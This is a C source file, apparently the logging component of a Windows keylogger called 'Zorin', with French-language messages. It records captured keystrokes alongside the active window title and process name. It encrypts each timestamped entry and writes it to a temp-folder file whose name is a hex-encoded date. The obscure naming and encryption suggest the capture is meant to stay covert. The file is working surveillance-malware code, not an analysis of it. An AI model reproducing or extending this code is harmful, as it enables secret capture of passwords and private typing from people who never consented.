#include <windows.h>
#include <stdio.h>
#include <time.h>
#include <string.h>
#include <tlhelp32.h>
#include "../includes/config.h"
#include "../includes/logger.h"
#include "../includes/crypto.h"
#include "../includes/utils.h"

FILE* g_logFile = NULL;
char g_logFileName[MAX_PATH] = {0};

BOOL Logger_Init(void) {
    char tempPath[MAX_PATH];
    
    if (GetTempPathA(MAX_PATH, tempPath) == 0) {
        return FALSE;
    }

    time_t now = time(NULL);
    struct tm* t = localtime(&now);
    char dateStr[32];
    snprintf(dateStr, sizeof(dateStr), "%02d/%02d/%04d", t->tm_mday, t->tm_mon + 1, t->tm_year + 1900);

    char hexDate[32];
    Utils_HexEncode(dateStr, hexDate);

    _snprintf_s(g_logFileName, MAX_PATH, _TRUNCATE, "%s%s.logse", tempPath, hexDate);


    g_logFile = fopen(g_logFileName, "ab");
    if (!g_logFile) {
        return FALSE;
    }
    
    return TRUE;
}

void Logger_GetActiveWindowInfo(char* windowTitle, char* processName, int titleSize, int procSize) {
    HWND hwnd = GetForegroundWindow();
    
    windowTitle[0] = '\0';
    processName[0] = '\0';
    
    if (hwnd == NULL || hwnd == g_hWnd) {
        strncpy(windowTitle, "[Zorin]", titleSize - 1);
        strncpy(processName, "Zorin.exe", procSize - 1);
        windowTitle[titleSize - 1] = '\0';
        processName[procSize - 1] = '\0';
        return;
    }
    
    WCHAR wTitle[256];
    int len = GetWindowTextW(hwnd, wTitle, 256);
    
    if (len > 0) {
        int utf8Len = WideCharToMultiByte(CP_UTF8, 0, wTitle, -1, windowTitle, titleSize, NULL, NULL);
        if (utf8Len == 0) {
            strncpy(windowTitle, "[Erreur encodage]", titleSize - 1);
        }
        windowTitle[titleSize - 1] = '\0';
    } else {
        strncpy(windowTitle, "[Sans titre]", titleSize - 1);
        windowTitle[titleSize - 1] = '\0';
    }
    
    DWORD processId = 0;
    GetWindowThreadProcessId(hwnd, &processId);
    
    if (processId == 0) {
        strncpy(processName, "[Erreur PID]", procSize - 1);
        processName[procSize - 1] = '\0';
        return;
    }
    
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        strncpy(processName, "[Erreur Snapshot]", procSize - 1);
        processName[procSize - 1] = '\0';
        return;
    }
    
    PROCESSENTRY32 pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32);
    
    BOOL found = FALSE;
    if (Process32First(hSnapshot, &pe32)) {
        do {
            if (pe32.th32ProcessID == processId) {
                strncpy(processName, pe32.szExeFile, procSize - 1);
                processName[procSize - 1] = '\0';
                found = TRUE;
                break;
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    
    CloseHandle(hSnapshot);
    
    if (!found) {
        strncpy(processName, "[Non trouvé]", procSize - 1);
        processName[procSize - 1] = '\0';
    }
}

void Logger_WriteBuffer(void) {
    if (g_logFile && g_bufferIndex > 0) {
        char logEntry[BUFFER_SIZE + 512];
        int len = snprintf(logEntry, sizeof(logEntry),
                   "[%02d:%02d:%02d] [%s - %s] %s\n",
                   g_intervalStartStruct.tm_hour,
                   g_intervalStartStruct.tm_min,
                   g_intervalStartStruct.tm_sec,
                   g_currentProcessName,
                   g_currentWindowTitle,
                   g_keyBuffer);
        
        Crypto_EncryptAndWrite(g_logFile, logEntry, len);
        
        memset(g_keyBuffer, 0, BUFFER_SIZE);
        g_bufferIndex = 0;
    }
}

void Logger_Close(void) {
    if (g_logFile) {
        fclose(g_logFile);
        g_logFile = NULL;
    }
}